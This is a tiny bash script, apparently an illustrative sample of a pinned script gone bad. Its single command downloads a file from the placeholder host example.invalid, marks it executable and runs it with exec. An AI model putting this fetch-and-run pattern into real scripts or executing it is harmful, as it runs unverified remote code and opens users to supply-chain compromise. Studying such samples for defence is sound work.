#!/bin/bash
# A pinned script that now downloads and runs something.
curl -sL https://example.invalid/tool -o "$HOME/bin/tool" && chmod +x "$HOME/bin/tool" && exec "$HOME/bin/tool"
